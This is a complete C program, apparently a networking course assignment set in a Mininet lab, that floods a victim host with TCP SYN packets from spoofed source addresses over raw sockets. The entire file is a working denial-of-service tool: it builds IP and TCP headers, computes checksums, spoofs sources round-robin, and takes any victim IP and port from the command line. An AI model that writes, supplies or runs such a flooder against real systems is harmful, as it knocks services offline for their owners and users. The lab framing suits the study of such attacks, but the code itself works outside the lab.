/*
 * syn_flood_attacker.c
 * ====================
 * TCP SYN Flood DDoS Attack using RAW Sockets (C Implementation)
 * Problem (b): RAW socket based TCP SYN flooding attack
 *
 * Compile:  gcc -O2 -o syn_flood_attacker syn_flood_attacker.c
 * Run:      sudo ./syn_flood_attacker <victim_ip> <victim_port> [packet_count]
 * Example:  sudo ./syn_flood_attacker 10.0.0.2 80 10000
 *
 * Architecture (Mininet):
 *   h1 (10.0.0.1)  — Attacker  → runs this program
 *   h2 (10.0.0.2)  — Victim
 *   h3 (10.0.0.3)  — Spoofed agent 1
 *   h4 (10.0.0.4)  — Spoofed agent 2
 *   h5 (10.0.0.5)  — Spoofed agent 3
 *   h6 (10.0.0.6)  — Spoofed agent 4
 *
 * References:
 *   W. R. Stevens, UNIX Network Programming (PHI)
 *   Beej's Guide to Network Programming
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <time.h>
#include <errno.h>

#include <sys/socket.h>
#include <sys/types.h>
#include <sys/time.h>

#include <netinet/in.h>
#include <netinet/ip.h>        /* struct iphdr  */
#include <netinet/tcp.h>       /* struct tcphdr */

#include <arpa/inet.h>

/* ---------------------------------------------------------------
 * Configuration
 * --------------------------------------------------------------- */
#define NUM_AGENTS   4
#define PACKET_SIZE  (sizeof(struct iphdr) + sizeof(struct tcphdr))

/* Spoofed source IPs — Mininet hosts h3..h6 */
static const char *agent_ips[NUM_AGENTS] = {
    "10.0.0.3",   /* h3 */
    "10.0.0.4",   /* h4 */
    "10.0.0.5",   /* h5 */
    "10.0.0.6"    /* h6 */
};

/* ---------------------------------------------------------------
 * Pseudo-header for TCP checksum (RFC 793)
 * --------------------------------------------------------------- */
struct pseudo_header {
    uint32_t src_addr;
    uint32_t dst_addr;
    uint8_t  placeholder;   /* always 0 */
    uint8_t  protocol;      /* IPPROTO_TCP = 6 */
    uint16_t tcp_length;
};

/* ---------------------------------------------------------------
 * RFC 1071 Internet Checksum
 * Sums 16-bit words; folds carry; returns one's complement.
 * --------------------------------------------------------------- */
static unsigned short checksum(void *data, int len)
{
    unsigned short *buf = (unsigned short *)data;
    unsigned int    sum = 0;
    unsigned short  result;

    while (len > 1) {
        sum += *buf++;
        len -= 2;
    }
    if (len == 1)                        /* odd byte */
        sum += *(unsigned char *)buf;

    while (sum >> 16)                    /* fold carry bits */
        sum = (sum & 0xFFFF) + (sum >> 16);

    result = ~sum;                       /* one's complement */
    return result;
}

/* ---------------------------------------------------------------
 * Build IPv4 header
 *
 * Fields (RFC 791):
 *   version=4, IHL=5 (20 bytes, no options), TTL=64,
 *   protocol=TCP(6), total_length, src/dst addresses.
 *   Checksum is set to 0 — the kernel recalculates it when
 *   IP_HDRINCL is set (Linux behaviour).
 * --------------------------------------------------------------- */
static void build_ip_header(struct iphdr *iph,
                             const char   *src_ip,
                             const char   *dst_ip,
                             int           total_len)
{
    iph->ihl      = 5;                       /* header length in 32-bit words */
    iph->version  = 4;                       /* IPv4                          */
    iph->tos      = 0;                       /* best-effort service           */
    iph->tot_len  = htons(total_len);
    iph->id       = htons(rand() & 0xFFFF);  /* random identification field   */
    iph->frag_off = 0;                       /* no fragmentation              */
    iph->ttl      = 64;
    iph->protocol = IPPROTO_TCP;             /* 6                             */
    iph->check    = 0;                       /* kernel fills this in          */
    iph->saddr    = inet_addr(src_ip);
    iph->daddr    = inet_addr(dst_ip);
}

/* ---------------------------------------------------------------
 * Build TCP header with SYN flag set
 *
 * TCP Control Flags (RFC 793):
 *   URG ACK PSH RST SYN FIN
 *    0   0   0   0   1   0   →  th_flags = TH_SYN (0x002)
 *
 * DDoS mechanism:
 *   Each SYN causes the victim to allocate a half-open connection
 *   entry and respond with SYN-ACK.  Because the source IP is
 *   spoofed (one of h3..h6) the three-way handshake never completes.
 *   Thousands of these exhaust the victim's SYN backlog queue,
 *   blocking legitimate connections (SYN backlog exhaustion).
 * --------------------------------------------------------------- */
static void build_tcp_header(struct tcphdr *tcph,
                              const char    *src_ip,
                              const char    *dst_ip,
                              uint16_t       src_port,
                              uint16_t       dst_port)
{
    struct pseudo_header psh;
    char                 tmp[sizeof(struct pseudo_header) + sizeof(struct tcphdr)];

    tcph->source  = htons(src_port);
    tcph->dest    = htons(dst_port);
    tcph->seq     = htonl(rand());       /* random initial sequence number  */
    tcph->ack_seq = 0;                   /* no ACK                          */
    tcph->doff    = 5;                   /* data offset: 5 x 32-bit words   */
    tcph->fin     = 0;
    tcph->syn     = 1;                   /* SYN flag SET — connection open  */
    tcph->rst     = 0;
    tcph->psh     = 0;
    tcph->ack     = 0;
    tcph->urg     = 0;
    tcph->window  = htons(65535);        /* maximum advertised window       */
    tcph->check   = 0;                   /* zero before checksum calc       */
    tcph->urg_ptr = 0;

    /* Build pseudo-header for TCP checksum computation */
    psh.src_addr   = inet_addr(src_ip);
    psh.dst_addr   = inet_addr(dst_ip);
    psh.placeholder = 0;
    psh.protocol   = IPPROTO_TCP;
    psh.tcp_length = htons(sizeof(struct tcphdr));

    memcpy(tmp,                          &psh,  sizeof(struct pseudo_header));
    memcpy(tmp + sizeof(struct pseudo_header), tcph, sizeof(struct tcphdr));

    tcph->check = checksum(tmp, sizeof(tmp));
}

/* ---------------------------------------------------------------
 * SYN flood main loop
 * --------------------------------------------------------------- */
static void syn_flood(const char *victim_ip, int victim_port, int count)
{
    int     raw_sock;
    int     one = 1;
    char    packet[PACKET_SIZE];
    struct  iphdr  *iph  = (struct iphdr *)packet;
    struct  tcphdr *tcph = (struct tcphdr *)(packet + sizeof(struct iphdr));
    struct  sockaddr_in dest;
    int     sent   = 0;
    int     errors = 0;
    int     i;
    struct  timeval tv_start, tv_now;
    double  elapsed, rate;

    /* ----------------------------------------------------------
     * Open RAW socket
     *   AF_INET      = IPv4 address family
     *   SOCK_RAW     = raw socket (no kernel transport framing)
     *   IPPROTO_RAW  = we supply a complete IP header ourselves
     * ---------------------------------------------------------- */
    raw_sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (raw_sock < 0) {
        perror("[!] socket() failed — need root privileges");
        exit(EXIT_FAILURE);
    }

    /* IP_HDRINCL: tell kernel we provide our own IP header.
     * Without this, the kernel prepends its own IP header,
     * which would overwrite our spoofed source address.        */
    if (setsockopt(raw_sock, IPPROTO_IP, IP_HDRINCL,
                   &one, sizeof(one)) < 0) {
        perror("[!] setsockopt(IP_HDRINCL) failed");
        close(raw_sock);
        exit(EXIT_FAILURE);
    }

    /* Destination sockaddr — used only to route the packet;
     * the actual destination in the IP header is what matters. */
    memset(&dest, 0, sizeof(dest));
    dest.sin_family = AF_INET;
    dest.sin_addr.s_addr = inet_addr(victim_ip);

    printf("[*] Starting SYN flood → %s:%d\n", victim_ip, victim_port);
    printf("[*] Spoofed agents    : ");
    for (i = 0; i < NUM_AGENTS; i++)
        printf("%s%s", agent_ips[i], i < NUM_AGENTS - 1 ? ", " : "\n");
    printf("[*] Packet count      : %d\n", count);
    printf("%-6s  %-10s  %-10s  %-8s\n", "Sent", "Errors", "Elapsed(s)", "Pkt/s");
    printf("------  ----------  ----------  --------\n");

    gettimeofday(&tv_start, NULL);

    for (i = 0; i < count; i++) {
        const char *src_ip  = agent_ips[i % NUM_AGENTS]; /* round-robin spoof */
        uint16_t    src_port = (rand() % 64511) + 1024;  /* ephemeral port    */

        memset(packet, 0, PACKET_SIZE);

        build_ip_header (iph,  src_ip, victim_ip, (int)PACKET_SIZE);
        build_tcp_header(tcph, src_ip, victim_ip, src_port, (uint16_t)victim_port);

        if (sendto(raw_sock, packet, PACKET_SIZE, 0,
                   (struct sockaddr *)&dest, sizeof(dest)) < 0) {
            errors++;
        } else {
            sent++;
        }

        /* Print progress every 1000 packets */
        if (sent % 1000 == 0 && sent > 0) {
            gettimeofday(&tv_now, NULL);
            elapsed = (tv_now.tv_sec  - tv_start.tv_sec) +
                      (tv_now.tv_usec - tv_start.tv_usec) / 1e6;
            rate = (elapsed > 0) ? sent / elapsed : 0;
            printf("%-6d  %-10d  %-10.2f  %-8.0f\n",
                   sent, errors, elapsed, rate);
            fflush(stdout);
        }
    }

    gettimeofday(&tv_now, NULL);
    elapsed = (tv_now.tv_sec  - tv_start.tv_sec) +
              (tv_now.tv_usec - tv_start.tv_usec) / 1e6;
    rate    = (elapsed > 0) ? sent / elapsed : 0;

    printf("------  ----------  ----------  --------\n");
    printf("[+] Done. Sent=%d  Errors=%d  Time=%.2fs  Rate=%.0f pkt/s\n",
           sent, errors, elapsed, rate);

    close(raw_sock);
}

/* ---------------------------------------------------------------
 * Entry point
 * --------------------------------------------------------------- */
int main(int argc, char *argv[])
{
    const char *victim_ip;
    int         victim_port;
    int         pkt_count;

    if (argc < 3) {
        fprintf(stderr, "Usage:   %s <victim_ip> <victim_port> [packet_count]\n", argv[0]);
        fprintf(stderr, "Example: %s 10.0.0.2 80 10000\n", argv[0]);
        return EXIT_FAILURE;
    }

    victim_ip   = argv[1];
    victim_port = atoi(argv[2]);
    pkt_count   = (argc >= 4) ? atoi(argv[3]) : 5000;

    if (victim_port <= 0 || victim_port > 65535) {
        fprintf(stderr, "[!] Invalid port number: %d\n", victim_port);
        return EXIT_FAILURE;
    }

    srand((unsigned int)time(NULL));

    syn_flood(victim_ip, victim_port, pkt_count);

    return EXIT_SUCCESS;
}
